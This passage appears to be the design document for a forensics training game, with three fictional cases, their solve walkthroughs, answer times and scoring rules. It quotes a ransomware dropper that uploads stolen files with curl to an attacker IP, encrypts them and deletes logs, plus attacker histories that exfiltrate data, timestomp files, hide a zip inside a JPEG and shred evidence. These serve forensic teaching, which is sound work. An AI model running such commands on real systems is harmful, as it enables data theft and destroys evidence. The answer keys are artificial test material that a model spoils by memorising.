rm ~/.bash_history
```

(The right-hand column is added here for reading; the file contains only the epoch lines.)

**Inode map:** `fls -r -d /` prints 15 `grocery.txt`, 17 `Crestline_Offer.pdf`, 21 `Screenshot_...jpg`, 19 `.bash_history`, 20 `/tmp/q3_clients.zip` (in that order: directory walk order). Live: 18 `resignation_letter.docx`, 22 new `.bash_history`, 16 `offsite_2024.jpg`, 9 `.X0-lock`.

**Evidence and correct times:**

| # | Item (label) | Recover with | Truth (UTC) | Scoring dropdown choice | Why that field |
|---|---|---|---|---|---|
| 1 | `Crestline_Offer.pdf (deleted)` | `icat 17` (or `carve` → `carved_0037.pdf`, same hash) | 2025-03-12 18:30:00 | `$SI Created (B)` or `$FN Created (B)` | When the offer arrived on disk: inode birth time. Its C (23:07:50) is the deletion |
| 2 | `resignation_letter.docx` (live) | tag the live file | 2025-03-13 09:15:00 | `$SI Created (B)`, `$FN Created (B)` or `docx created` | Inode birth time, confirmed by `core.xml` created. `docx modified` (09:31) is the last save |
| 3 | `q3_clients.zip (deleted)` | `icat 20` (or `carved_0043.zip`) | 2025-03-13 23:02:15 | `$SI Created (B)` or `$FN Created (B)` | Birth of the zip. The entry times inside (Feb, Jan) are the source files' dates, not the zip date |
| 4 | `.bash_history (deleted original)` | `icat 19` | 2025-03-13 23:03:10 | `history: curl -s -F "file=@/tmp/q3_clients.zip" htt` | The `#1741906990` line above the curl command (`date -d @1741906990`). The file's own M time (23:08:05) is the shell exit time |
| 5 | `Screenshot_2025-03-13_23-04-40.jpg (deleted)` | `icat 21` (or `carved_0045.jpg`) | 2025-03-13 23:04:40 | `$SI Created (B)`, `$FN Created (B)` or `EXIF DateTimeOriginal (camera local)` | Birth time, matching the EXIF time and the filename |

**Why each matters (debrief copy):** offer = motive (the bonus depends on bringing clients); resign = intent to leave before the data was taken; zip = exactly which data was packaged; history = direct proof of exfiltration and of the cover-up; shot = the upload succeeded, and shows the share link.

**Decoys:** `grocery.txt (deleted)` ("A deleted file is not automatically evidence. This is a shopping list."), `offsite_2024.jpg` ("An ordinary team photo from November 2024"), `/tmp/.X0-lock (hidden)` ("A hidden file doesn't make it suspicious. This is the X server lock file.").

**Traps:**

- Plain `ls` shows nothing suspicious; deleted files only appear with `fls -d`.
- There are two `.bash_history` inodes. The live one (22, 73 bytes) is the cover story (neutral: tagging it scores nothing); the evidence is the deleted original (19, 408 bytes).
- The history's `$SI Created (B)` is 23:02:15, which is within 60 s of the true 23:03:10, but it is the **wrong field** (the copy names the epoch line), so it scores 0 for time. This is the test suite's "right second, wrong field" example for this case.
- Every deleted file's C time is 23:07:50 or so: that is when it was deleted, not when the event happened.
- The zip's internal entry times are a trap for "when was the zip made".

**Written hints (server only):**

1. Plain `ls` only shows live directory entries. Try `fls -r -d /` to list deleted entries (marked with *).
2. A deleted file's inode still points at its data blocks. `icat <inode>` recovers it into /recovered, where you can `tag` it.
3. The new .bash_history is suspiciously short. There are two .bash_history inodes. Recover the deleted one and read it with `cat`.
4. Lines like #1741906990 are Unix epochs. `date -d @1741906990` converts them to UTC. That is the time the next command ran.

**Step-by-step solve:**

```text
fls -r -d /
icat 17
strings /recovered/17_Crestline_Offer.pdf          # "Signing bonus: USD 40,000, conditional on "bringing a book of business""
tag /recovered/17_Crestline_Offer.pdf
exif /home/dreyes/Documents/resignation_letter.docx # creator Daniel Reyes, created 2025-03-13T09:15:00Z
tag /home/dreyes/Documents/resignation_letter.docx
icat 20
unzip -l /recovered/20_q3_clients.zip              # clients_q3.csv, pricing_2025.csv
tag /recovered/20_q3_clients.zip
icat 19
cat /recovered/19_.bash_history
date -d @1741906990                                # Thu, 13 Mar 2025 23:03:10 UTC
tag /recovered/19_.bash_history
icat 21
exif /recovered/21_Screenshot_2025-03-13_23-04-40.jpg
open /recovered/21_Screenshot_2025-03-13_23-04-40.jpg
tag /recovered/21_Screenshot_2025-03-13_23-04-40.jpg
```

Then in the Evidence tab: order offer, resign, zip, history, shot; choose the times in the table; Submit. With no help used this scores 100.

### Case 2: Locked Ledger (Medium)

**Metadata:** id `ransomware`, volume label `FIN-APP-02`, skills "Partial overwrites, Signature carving, Deletion (C) times".

**Story (brief).** At 07:30 on 2 June 2025 staff at Harlow & Finch found every CSV in `/srv/finance` on server fin-app-02 renamed to `*.lck`, next to a ransom note. The attackers say they stole the data before encrypting it. The auth log is missing and the dropper deleted itself. **Objectives:** recover the deleted auth log, the dropper script, the exfiltrated archive and the unencrypted payroll file; rebuild the attack timeline from initial access to ransom note.

**What really happened:** an SSH brute force against the `deploy` account from `185.220.101.47` (described in the debrief as a Tor exit node) succeeded at 02:14:09; the attacker escalated with sudo, dropped `upd.sh` in a hidden `/tmp/.cache` directory, staged a manifest, zipped the finance CSVs for exfiltration (double extortion), "encrypted" them (the originals were only unlinked), dropped the ransom note and wallpaper, and deleted the auth log, the archive (its inode wiped) and the dropper. Ninety seconds after the cleanup (02:20:00), routine system logging reused the auth log's first two blocks.

**The dropper (recovered `upd.sh`), abridged:**

```text
T=/tmp/.cache
cd /srv/finance || exit 1
date -u +"staged %Y-%m-%dT%H:%M:%SZ host=$(hostname)" > $T/manifest.txt
zip -q $T/f.zip *.csv $T/manifest.txt
curl -s -T $T/f.zip http://185.220.101.47:8080/drop/fin-app-02.zip
for f in *.csv; do openssl enc -aes-256-cbc ... -in "$f" -out "$f.lck" && rm -f "$f"; done
cat > README_RESTORE.txt <<'EOT' ... EOT
rm -f /var/log/auth.log $T/f.zip "$0"
```

**Scripted operations (UTC, in script order):**

| Time | Op | Path | Notes |
|---|---|---|---|
| 2025-01-15 09:00 | mkdir | `/var`, `/var/log` | |
| 2025-06-02 02:15:40 | write | `/var/log/auth.log` | 1,546 B, blocks 21 to 24. Cron sessions at 01:00, 01:30, 02:00; failed passwords for `deploy` from 185.220.101.47 at 02:10:14, 02:10:52, 02:11:37, 02:12:20, 02:13:05, 02:13:58; **Accepted password at 02:14:09** (port 51514); session opened; `sudo ... COMMAND=/usr/bin/bash` at 02:15:40. **Evidence: auth** |
| 2025-01-15 09:00 to 09:05 | mkdir | `/var/www`, `/var/www/html`, `/srv`, `/srv/finance`, `/home`, `/home/deploy`, `/tmp` | |
| 2025-01-15 09:05 | write | `/home/deploy/.profile` | |
| 2025-05-20 10:00 | write | `/var/www/html/index.html` | |
| 2025-02-03 10:00 / 2025-05-20 10:01 | write / delete | `/var/www/html/old_index.html` | **Decoy** |
| 2025-05-25 06:25 / 2025-06-01 06:25 | write / delete | `/var/log/dpkg.log.1` | logrotate. **Decoy** |
| 2025-05-28 14:10 | write | `/srv/finance/vendors.csv` | |
| 2025-05-30 16:45 | write | `/srv/finance/payroll_2025.csv` | 4 employees with IBANs |
| 2025-05-30 16:50 | write (hidden) | `/srv/finance/.~lock.vendors.csv#` | LibreOffice lock. **Decoy** |
| 2025-06-02 02:16:20 | mkdir | `/tmp/.cache` | |
| 02:16:30 | write | `/tmp/.cache/upd.sh` | 757 B. **Evidence: dropper** |
| 02:17:10 | write | `/tmp/.cache/manifest.txt` | `staged 2025-06-02T02:17:10Z host=fin-app-02` |
| 02:17:11 | write | `/tmp/.cache/f.zip` | entries payroll (2025-05-30 16:45:00), vendors (2025-05-28 14:10:00), manifest (2025-06-02 02:17:10). **Evidence: exfil** |
| 02:17:40 / 02:17:41 | write / delete | `payroll_2025.csv.lck` / `payroll_2025.csv` | the plaintext is only unlinked. **Evidence: plain** |
| 02:17:42 / 02:17:43 | write / delete | `vendors.csv.lck` / `vendors.csv` | |
| 02:18:05 | write | `/srv/finance/README_RESTORE.txt` | BTC wallet, contact, ID `LCK-4471-AX`. **Evidence: note** |
| 02:18:06 | write | `/srv/finance/READ_ME.jpg` | EXIF Make LCK, Model builder, DateTimeOriginal 2025:05:11 20:02:44 |
| 02:18:30 | delete | `/var/log/auth.log` | C = 02:18:30 |
| 02:18:30 | **wipe** | `/tmp/.cache/f.zip` | inode 22 zeroed |
| 02:18:30 / 02:18:31 | delete | `manifest.txt` / `upd.sh` | |
| 02:20:00 | write, `reuse: true` | `/var/log/syslog.1` | 848 B, first-fit onto blocks 21 and 22 |

The `.lck` files are `LCK1` plus xorshift noise (plaintext length + 16 bytes): `file` says `data`.

**Inode map:** `fls -r -d /` prints 4 `(realloc)` `/var/log/auth.log`, 15 `dpkg.log.1`, 14 `old_index.html`, 16 `vendors.csv`, 17 `payroll_2025.csv`, 20 `upd.sh`, 21 `manifest.txt`. Inode 22 is gone (`istat 22`: "inode 22 is unused").

**The partial overwrite, concretely.** `istat 4` shows "Direct blocks: 21 22 23 24" and two warnings: blocks 21 and 22 now belong to inode 27 (`syslog.1`). `icat 4` recovers 1,546 bytes with "⚠ 2 of 4 blocks were reallocated". `strings` on it shows nine `systemd[1]` lines from `syslog.1`, then a fragment " Failed password for deploy from 185.220.101.47 port 50231 ssh2" (the 02:11:37 line, surviving in the **slack** of block 22 after the 848-byte syslog ended), then the intact lines from 02:12:20 to the 02:15:40 sudo. The cron lines and the first two failures are gone for good; the "Accepted password" line survives in the intact tail (blocks 23 and 24).

**Evidence and correct times:**

| # | Item | Recover with | Truth (UTC) | Scoring choice | Why that field |
|---|---|---|---|---|---|
| 1 | `auth.log (deleted, partly overwritten)` | `icat 4` | 2025-06-02 02:14:09 | **type it manually**: no candidate is within 60 s | The time is the "Accepted password" line inside the log. The inode times (02:15:40) only show when the log was last written, 91 s later |
| 2 | `upd.sh dropper (deleted)` | `icat 20` | 02:16:30 | `$SI Created (B)` or `$FN Created (B)` | Birth of the script. C (02:18:31) is when it deleted itself |
| 3 | `f.zip exfil archive (carved)` | `carve` → `carved_0043.zip` | 02:17:10 | `zip entry manifest.txt (local time)` | Carved files have no inode; the manifest entry time inside the zip is the staging time, and the server clock is UTC |
| 4 | `payroll_2025.csv (deleted plaintext)` | `icat 17` | 02:17:41 | `$SI Changed (C)` | The C time of a deleted inode is the moment it was unlinked. B, M, A all say 2025-05-30 16:45 (when it was written) |
| 5 | `README_RESTORE.txt` (live) | tag the live file | 02:18:05 | `$SI Created (B)` or `$FN Created (B)` | Birth time of the note (M, A, C have the same second but are the wrong field) |

**Why each matters:** auth = initial access via a weak password, brute-forced from a Tor exit node; dropper = the attacker's whole playbook (stage, exfiltrate, encrypt, delete evidence); exfil = proves the data was stolen, not only encrypted, which triggers breach notification; plain = the ransomware only unlinked the original, so the plaintext is recoverable without paying; note = wallet and contact for threat-intel correlation.

**Decoys:** `old_index.html (deleted)` (deleted two weeks earlier during a normal site update), `dpkg.log.1 (deleted)` (removed by routine logrotate on 1 June), `.~lock.vendors.csv# (hidden)` (LibreOffice lock file left by a staff member on 30 May). Neutral: `manifest.txt` and `vendors.csv` (deleted), the `.lck` files, `READ_ME.jpg`, `syslog.1`.

**Traps:** the auth log is partial and starts with unrelated syslog text; its inode times are not the login time; `f.zip` is invisible to `fls` (wiped inode) and only `carve` finds it; carved files have no timestamps, so read the times inside; the deletion time is C, not M; several deleted files are routine (decoys) and two more are neutral; the hidden directory is `/tmp/.cache` (hidden by its dot name).

**Written hints:**

1. Start with `fls -r -d /`. The attacker hid their tools in a dot-directory under /tmp.
2. The recovered auth.log starts with junk. `istat` shows some of its blocks now belong to another file. Read what survives with `strings`.
3. Some files lose their inode entirely. `carve` scans unallocated space for file signatures (PK.., %PDF, JPEG) and needs no metadata.
4. Carved files have no timestamps of their own. `unzip -l` shows the times stored inside the archive.
5. To time a deletion, look at the C (change) time of the deleted inode, not M.

**Step-by-step solve:**

```text
fls -r -d /
istat 4                                   # blocks 21, 22 now belong to inode 27
icat 4
grep accepted /recovered/4_auth.log       # Jun  2 02:14:09 ... Accepted password for deploy from 185.220.101.47
tag /recovered/4_auth.log
icat 20
cat /recovered/20_upd.sh
tag /recovered/20_upd.sh
carve                                     # ZIP block 43, 708 B -> /recovered/carved_0043.zip
unzip -l /recovered/carved_0043.zip       # manifest.txt 2025-06-02 02:17:10
tag /recovered/carved_0043.zip
icat 17
cat /recovered/17_payroll_2025.csv
istat 17                                  # Changed (C): 2025-06-02 02:17:41 UTC  <- set when the file was deleted
tag /recovered/17_payroll_2025.csv
cat /srv/finance/README_RESTORE.txt
tag /srv/finance/README_RESTORE.txt
```

Board order: auth, dropper, exfil, plain, note. For auth choose "Enter a time manually (UTC)" and type `2025-06-02 02:14:09`.

### Case 3: Backdated (Hard)

**Metadata:** id `fraud`, volume label `HFA-LT-0388`, skills "Timestomp detection, EXIF GPS and timezones, Data hidden after EOI".

**Story (brief).** Harbor Supply Co. says it never issued invoice HS-2231 for $48,500. Accounts payable manager Kyle Vance paid it anyway, and the money went to "K. Vance LLC". Vance says the invoice was approved routinely in January, and that on 2 April 2025 he left the London office at 17:00 and spent the evening at home. Internal Audit sent a notice that day; his laptop was imaged the next morning. "Test his story: timestamps can lie." **Objectives:** find evidence of forged timestamps and establish when the invoice was really created; recover proof of where Vance was that evening and where the money went; watch out for timezones (London was on BST, UTC+1).

**What really happened:** the audit notice arrived at 17:38 UTC. Within half an hour he created the fake invoice (payee K. Vance LLC), then ran his own `ts.py` to backdate it to 10 January. At 18:48 UTC he photographed something in the office car park (GPS 51.5054, -0.0235), which breaks his "home after 17:00" alibi. At 19:12 UTC he zipped the shell-company bank details and the forged vendor-master change, appended the zip to an innocent receipt image, shredded the originals, and deleted the audit notice and the photo.

**The deleted history (inode 14), as recovered:**

```text
cd ~
#1743618160    2025-04-02 18:22:40 UTC
python3 ~/bin/ts.py Documents/Invoices/invoice_HS-2231.docx "2025-01-10 09:04:00"
#1743621150    19:12:30
zip vault.zip bank_details.txt vendor_setup.txt
#1743621161    19:12:41
cat IMG_0007.jpg vault.zip > Pictures/receipt.jpg
#1743621182    19:13:02
shred -u bank_details.txt vendor_setup.txt vault.zip IMG_0007.jpg
#1743621605    19:20:05
rm Downloads/audit_notice.pdf Pictures/IMG_2291.jpg
```

**Scripted operations (UTC, in script order):**

| Time | Op | Path | Notes |
|---|---|---|---|
| 2024-09-01 08:00 | mkdir | `/home`, `/home/kvance`, `Documents`, `Documents/Invoices`, `Downloads`, `Pictures`, `bin` | |
| 2024-09-01 08:00 | write | `.profile` | `HISTTIMEFORMAT="%F %T "`, `TZ=Europe/London` |
| 2025-01-10 08:52 | write | `Invoices/invoice_HS-2198.docx` | genuine: creator "Harbor Supply AR", core.xml created/modified 2025-01-09T15:30:00Z, $6,200 to Harbor Supply Co. **Decoy** |
| 2025-03-20 11:00 / 2025-03-28 16:10 | write / delete | `Downloads/budget_draft.pdf` | **Decoy** |
| 2025-03-29 13:15 | write | `Pictures/IMG_2290.jpg` | iPhone 14, DateTimeOriginal 2025:03:29 13:02:51 +00:00, GPS 51.5145, -0.1406 (13:02:51 UTC). **Decoy** |
| 2025-03-30 21:40 | write | `bin/ts.py` | "set atime/mtime/birth" script |
| 2025-04-01 17:00 | write | `.bash_history` | inode 14 is born here (`ls`, `cd Documents`) |
| 2025-04-02 17:40 | write | `Downloads/audit_notice.pdf` | "Sent: 2025-04-02 17:38 UTC", "Do not delete or modify any records." **Evidence: audit** |
| 2025-04-02 18:05 | write | `Invoices/invoice_HS-2231.docx` | creator Kyle Vance, revision 3, core.xml created 18:04:30Z, modified 18:20:00Z, zip time 19:20:00 (BST). **Evidence: invoice** |
| 18:22:40 | **stomp** | `invoice_HS-2231.docx` | sets $SI B, M, A to 2025-01-10T09:04:00Z |
| 18:52 | write | `Pictures/IMG_2291.jpg` | iPhone 14, DateTimeOriginal 2025:04:02 19:48:10, OffsetTimeOriginal +01:00, GPS 51.5054, -0.0235 at 18:48:10 UTC. **Evidence: photo** |
| 19:12:41 | write | `Pictures/receipt.jpg` | 200×140 receipt JPEG (2,935 B) + vault zip (463 B): `bank_details.txt` (20:12:25 BST, stored as 20:12:24), `vendor_setup.txt` (20:12:28). **Evidence: vault** |
| 19:20:10 | write (`as: 'old-history'`) | `.bash_history` | the full 363-byte history rewrites inode 14. **Evidence: history** |
| 19:20:05 | **wipe** | `Downloads/audit_notice.pdf` | inode 15 zeroed |
| 19:20:05 | delete | `Pictures/IMG_2291.jpg` | |
| 19:25:00 | delete | `.bash_history` (inode 14) | |
| 19:25:30 | write | `.bash_history` (new inode 19) | `ls`, `exit` |

**What `istat 16` shows (the timestomp):**

```text
$STANDARD_INFORMATION times (user-modifiable):
  Created  (B): 2025-01-10 09:04:00 UTC
  Modified (M): 2025-01-10 09:04:00 UTC
  Accessed (A): 2025-01-10 09:04:00 UTC
  Changed  (C): 2025-04-02 18:05:00 UTC
$FILE_NAME times (set by the filesystem):
  Created  (B): 2025-04-02 18:05:00 UTC
  Modified (M): 2025-04-02 18:05:00 UTC

⚠ TIMESTOMP INDICATOR: $SI times are earlier than $FN creation. $SI was probably forged.
```

Compare `istat 10` (the genuine HS-2198): all six times agree at 2025-01-10 08:52:00, and `exif` shows author Harbor Supply AR. A file cannot be born on the filesystem after it was "created", so $SI B < $FN B is the tell.

**Evidence and correct times:**

| # | Item | Recover with | Truth (UTC) | Scoring choice | Why that field |
|---|---|---|---|---|---|
| 1 | `audit_notice.pdf (carved)` | `carve` → `carved_0040.pdf`, then `strings` | 2025-04-02 17:38:00 | **type it manually**: the carved PDF offers no candidates | The inode was wiped; the "Sent: 2025-04-02 17:38 UTC" line inside the PDF is the time |
| 2 | `invoice_HS-2231.docx (timestomped)` (live) | tag the live file | 18:05:00 | `$FN Created (B)`, or `docx created` (18:04:30, within 60 s) | $FN birth, or core.xml created. The $SI times say January because they were forged; `$SI Changed (C)` is at the right second but is the wrong field |
| 3 | `.bash_history (deleted original)` | `icat 14` | 18:22:40 | `history: python3 ~/bin/ts.py Documents/Invoices/inv` | The `#1743618160` epoch above the ts.py command. The inode's B (2025-04-01 17:00) is when the file was first created, M (19:20:10) the shell exit, C (19:25:00) the deletion |
| 4 | `IMG_2291.jpg (deleted)` | `icat 17` (or `carved_0045.jpg`) | 18:48:10 | `EXIF GPSDateTime (UTC)` | GPS time is always UTC. DateTimeOriginal 19:48:10 is BST local (+01:00), one hour off. The inode B (18:52) is when it landed on the laptop |
| 5 | `vault.zip hidden in receipt.jpg` | `carve /home/kvance/Pictures/receipt.jpg` → `receipt.jpg.embedded_0.zip` | 19:12:30 | **type it manually** (`2025-04-02 19:12:30`, the zip command's epoch from the history) | The entry times inside are BST wall clock (20:12, so 19:12 UTC); the dropdown reads them as UTC, an hour off. Typing 19:12:24 (entry time minus one hour) would also be inside the tolerance |

**Why each matters:** audit = the trigger, everything after is a reaction; invoice = timestomping, $SI birth earlier than $FN birth cannot happen naturally; history = his own commands show the forgery, the stego trick and the deletions; photo = breaks the alibi (at the office after 17:00); vault = links the payment to his shell company (`Beneficiary: K. Vance LLC (Delaware)`, `IBAN: GB33MRDN40051512345678`, "Remit-to changed: Harbor Supply Co. -> K. Vance LLC", "Approver (forged): R. Okafor"), and data after a JPEG's FFD9 marker is ignored by image viewers.

**Decoys:** `invoice_HS-2198.docx` (a genuine January invoice: $SI and $FN agree and the author is Harbor Supply), `IMG_2290.jpg` (a lunch photo from 29 March in Soho), `budget_draft.pdf (deleted)` (deleted a week before the audit notice, a routine cleanup). Neutral: `receipt.jpg` itself (the carrier, not the payload), `ts.py`, `.profile`, the new `.bash_history`.

**Traps:** forged $SI times on the invoice; a genuine invoice next to it as a decoy; a wiped inode (the history says `rm`, but the inode is gone, so `fls` cannot see it); local-time EXIF; local-time zip entries; a JPEG with a zip appended (`file` still says "JPEG image data", `exif` finds nothing, and `unzip -l` on the whole JPEG lists no entries until the zip is carved out); tagging the carrier instead of the payload earns nothing.

**Written hints:**

1. `istat` on each invoice. Compare the $SI birth time with the $FN birth time. If $SI is earlier, it was forged.
2. For a docx, `exif` also reads its internal core.xml metadata: who created it and when.
3. The audit notice PDF has no inode left. `carve` unallocated space, then `strings` the result.
4. Photo times: DateTimeOriginal is local time. GPSDateTime is UTC. London is UTC+1 in April.
5. receipt.jpg is bigger than a 200x140 image should be. `carve receipt.jpg` looks for files hidden inside it.

**Step-by-step solve:**

```text
fls -r -d /                                           # 11 budget_draft.pdf, 17 IMG_2291.jpg, 14 .bash_history
istat 16                                              # TIMESTOMP INDICATOR
istat 10                                              # genuine invoice for comparison
exif /home/kvance/Documents/Invoices/invoice_HS-2231.docx   # Kyle Vance, created 2025-04-02T18:04:30Z
tag /home/kvance/Documents/Invoices/invoice_HS-2231.docx
icat 14
cat /recovered/14_.bash_history
date -d @1743618160                                   # Wed, 02 Apr 2025 18:22:40 UTC
tag /recovered/14_.bash_history
carve                                                 # PDF 31 (decoy), PDF 40, JPG 45
strings /recovered/carved_0040.pdf                    # (Sent: 2025-04-02 17:38 UTC)
tag /recovered/carved_0040.pdf
icat 17
exif /recovered/17_IMG_2291.jpg                       # GPSDateTime (UTC) 2025:04:02 18:48:10, GPSPosition 51.50540, -0.02350
tag /recovered/17_IMG_2291.jpg
ls -l /home/kvance/Pictures                           # receipt.jpg is 3398 bytes
carve /home/kvance/Pictures/receipt.jpg               # ZIP at offset 2935 (0xb77), 463 bytes
unzip -l /recovered/receipt.jpg.embedded_0.zip
unzip -p /recovered/receipt.jpg.embedded_0.zip bank_details.txt
tag /recovered/receipt.jpg.embedded_0.zip
```

Board order: audit, invoice, history, photo, vault. Manual times for audit (17:38:00) and vault (19:12:30).

### The three true timelines at a glance

| The Resignation | Locked Ledger | Backdated |
|---|---|---|
| 03-12 18:30:00 offer downloaded | 06-02 02:14:09 SSH brute force succeeds | 04-02 17:38:00 audit notice sent |
| 03-13 09:15:00 resignation drafted | 02:16:30 dropper lands | 18:05:00 fake invoice created |
| 23:02:15 client data zipped | 02:17:10 data staged for exfiltration | 18:22:40 invoice backdated with ts.py |
| 23:03:10 zip uploaded with curl | 02:17:41 plaintext payroll unlinked | 18:48:10 photo at the office car park |
| 23:04:40 upload screenshot | 02:18:05 ransom note dropped | 19:12:30 bank details hidden in receipt.jpg |


---

## 12. Scoring

Source: `src/score.ts` (pure, no I/O). The same function runs in the leaderboard Pages Function and in the vite dev shim. The browser never calls `score()`: the Results screen shows the server's graded result (`App.submit` calls `grade()`, which POSTs to `/api/leaderboard` without a name).

### Inputs

```ts
type Submission = {
  tagged: string[]                                          // SHA-256 of every item on the board
  timeline: { sha: string; t: number | null; source?: string }[]  // board order, chosen Unix time, label of the field it came from
  hints: number                                             // ignored by the server, which reads KV
  questions?: number                                        // ignored by the server, which reads KV
}
export const W = { recovery: 40, order: 25, time: 25, precision: 10, hint: 5, question: 2, decoy: 3, tolerance: 60 }
```

In the UI every tagged card is also on the timeline (`timeline = tags.map(...)`), so "tagged" and "placed" coincide; the server can still receive them separately. A card whose time was chosen from the dropdown sends the candidate's label as `source`; a hand-typed time (`pick === 'custom'`) sends no source.

### The formulas

Let `n` be the number of evidence items (5 in every case).

| Part | Formula | Max |
|---|---|---|
| Recovery | `40 × found / n`, where `found` = evidence SHA-256s present in `tagged` | 40 |
| Timeline order | `25 × good / pairs` over every pair of evidence items with **different** truth times (`pairs` = 10 for 5 items). A pair is "good" only if **both** items are tagged **and** placed and their board order matches the true order | 25 |
| Timestamp accuracy | `25 × timed / n`, where an item is timed if it is found, its chosen `t` is within ±`W.tolerance` (60 s) of the truth, **and** the field it came from is one the case names (below) | 25 |
| Precision | `10 × found / max(1, flagged)`, where `flagged` = tagged SHA-256s that are in the key (evidence or decoy). No clamp | 10 |
| Decoy penalty | `3 × decoys tagged`, subtracted from the total | |
| Help penalty | `5 × hints + 2 × questions`, subtracted from the total | |
| Total | `max(0, round(recovery + order + time + precision − decoyPenalty − hintPenalty))` | 100 |

Details that matter:

- **First placement wins.** If a SHA appears twice in the timeline, only its first position and time count ("a repeat is a UI bug, not a second opinion").
- **Equal truths** drop out of the pair count entirely, so swapping two simultaneous events costs nothing (no case currently has two evidence items at the same second).
- **Unknown SHA-256s** (neutral files) are not counted as flagged and the server also drops them from the timeline.
- `null` times count as placed but not timed: order can score even with no times chosen.
- The returned object carries `parts` (with a human note per part, e.g. "9/10 pairs correct (5 of 5 items recovered)"), `per` (per evidence item: `found`, `placed`, `chosen`, `source`, `timeSourceOk`, `timeOk` plus the label, event, truth, timeSource and why), `decoys` (the flagged ones with their explanation), `decoyPenalty` and `hintPenalty`.

### "Read from a field the case names"

A ±60 s window alone does not discriminate, because a wrong inode field is often within a second of the right one. So the field must match too. Both sides are reduced to field codes:

**Board labels → one field (`LABELS`, first match wins):**

| Label starts with | Field |
|---|---|
| `$SI Created` or `$FN Created` | `b` |
| `$SI Modified` | `m` |
| `$SI Accessed` | `a` |
| `$SI Changed` | `c` |
| `EXIF GPS` | `gps` |
| `EXIF` (any other) | `exif` |
| `docx` | `docx` |
| `zip entry` | `zip` |
| `history:` | `epoch` |

**The case's `timeSource` prose → every field it mentions (`COPY`, case-insensitive):**

| Pattern | Field |
|---|---|
| `$fn`, "birth time", "(b)", the word "created" | `b` |
| "change time", "(c)", "unlinked" | `c` |
| "gps" | `gps` |
| `#` followed by 6+ digits, or "epoch" | `epoch` |
| "exif", "datetimeoriginal" | `exif` |
| "docx", "core.xml" | `docx` |
| "(m)", "modified" | `m` |
| "(a)", "accessed" | `a` |
| the word "zip", "entry time", "unzip" | `zip` |

Rule: `timeSourceOk = (no source sent) || (copy names no field) || (copy names this field)`.

- A **hand-typed** time names no field, so it can never be the wrong field. It must still be within 60 s.
- Copy that names **no** field (Locked Ledger's auth log, Backdated's audit notice, where the time is a line of text inside the file) makes the field check a no-op.
- Copy that mentions a field even to dismiss it still endorses it (Resignation's zip copy says "Entry times inside the zip are ... not the zip date", so `zip` is an accepted field there); the tolerance then does the work, because those entry times are weeks off. The pattern "last written" was deliberately left out so that the auth log's "The inode times only show when the log was last written" does not endorse M.

**Accepted fields per item (verified by running `score()`):**

| Case / item | Accepted fields | Dropdown choices that actually score |
|---|---|---|
| insider / offer | b | `$SI Created (B)`, `$FN Created (B)` |
| insider / resign | b, docx | B, $FN B, `docx created` |
| insider / zip | b, zip | B, $FN B (zip entries are weeks off) |
| insider / history | epoch | `history: curl ...` (23:03:10) and, because it is 55 s away, also `history: zip ...` (23:02:15) |
| insider / shot | b, exif | B, $FN B, `EXIF DateTimeOriginal (camera local)` |
| ransomware / auth | any (no field named) | none; type `02:14:09` |
| ransomware / dropper | b | B, $FN B |
| ransomware / exfil | zip | `zip entry manifest.txt (local time)` |
| ransomware / plain | c | `$SI Changed (C)` |
| ransomware / note | b | B, $FN B |
| fraud / audit | any (no field named) | none (no candidates); type `17:38:00` |
| fraud / invoice | b, docx | `$FN Created (B)`, `docx created` (18:04:30) |
| fraud / history | epoch | `history: python3 ~/bin/ts.py ...` |
| fraud / photo | gps, exif | `EXIF GPSDateTime (UTC)` (DateTimeOriginal is accepted as a field but an hour off) |
| fraud / vault | epoch, zip | none (zip entries are BST, an hour off); type `19:12:30` |

### Worked examples (insider key, computed with the real `score()`)

| Run | Recovery | Order | Time | Precision | Penalties | Total |
|---|---|---|---|---|---|---|
| Perfect: 5 tagged, true order, right fields, no help | 40 | 25 (10/10) | 25 (5/5) | 10 (5/5) | 0 | **100** |
| Realistic: 5 tagged + `grocery.txt` decoy; zip and history swapped; history timed from `$SI Created (B)` (55 s off, wrong field); 1 hint; 2 questions | 40 | 22.5 (9/10) | 20 (4/5) | 8.33 (5/6) | −3 decoy, −9 help | 78.83 → **79** |
| Only offer, zip and history found, correctly ordered and timed, no help | 24 | 7.5 (3/10 pairs) | 15 (3/5) | 10 (3/3) | 0 | 56.5 → **57** |
| All 5 evidence tagged, no times, no ordering effort (timeline empty) | 40 | 0 | 0 | 10 | 0 | **50** |
| "Spray": 5 evidence + all 3 decoys, empty timeline | 40 | 0 | 0 | 6.25 (5/8) | −9 | 37.25 → **37** |
| Perfect but board in reverse order | 40 | 0 (0/10) | 25 | 10 | 0 | **75** |
| Perfect order, no times chosen | 40 | 25 | 0 | 10 | 0 | **75** |
| Perfect with 4 hints | 40 | 25 | 25 | 10 | −20 | **80** |
| Perfect + one decoy | 40 | 25 | 25 | 8.33 (5/6) | −3 | 95.33 → **95** |
| Only the 3 decoys | 0 | 0 | 0 | 0 (0/3) | −9 | −9 → **0** |

The Results screen labels the total: 90 or more "Expert examiner", 70 or more "Solid analyst", 40 or more "Junior analyst", otherwise "Keep digging".

### The anti-gaming reasoning, rule by rule

| Rule | What it prevents |
|---|---|
| Items are identified by SHA-256 of recovered bytes | Claiming a file you never recovered, or a damaged copy. Also makes scoring independent of method: `icat` and `carve` of the same bytes are the same item |
| Order counts only pairs where **both** items are tagged and placed | Earning order points by dragging cards around without recovering anything. A perfect timeline with nothing tagged scores 0 (tested) |
| Every pair stays in the denominator | Tagging one or two items and getting "perfect order"; two correct items earn 1/10 of the order points, not 25 |
| Time must be within ±60 s **and** from a named field | Guessing the nearest plausible field. The deleted Resignation history's B time is 55 s from the truth but scores nothing |
| Hand-typed times skip the field check | Making items whose time lives in content (a log line, a PDF line) impossible to earn |
| Precision is a real ratio, no clamp | Tagging everything that `fls -r -d /` prints: decoys inflate the denominator |
| Flat −3 per decoy on top | The ratio alone costs a single decoy under 2 points when 5 items are found, not enough to make blind tagging pointless. Together, spraying all 3 decoys costs 12.75 points (tested: the spray scores less than evidence only) |
| Hints and questions are counted in KV, not taken from the client | Under-reporting help. The server ignores `hints` and `questions` in the body |
| Hints are sequential, and re-reading a paid hint is free | Jumping straight to the last, most revealing hint for one penalty; double-charging a restored session |
| Floor at 0 | Negative totals (a decoy-only board would be −9) |
| Server re-grades everything | Editing the score in the browser. There is no client-side grading to tamper with |
| Duplicate SHA: first placement wins | A board that lists an item twice to hedge its position or time |
| Unknown SHA-256s are ignored | Padding the board with arbitrary hashes. (The flip side: tagging neutral files is free, see section 20) |

---

## 13. Backend

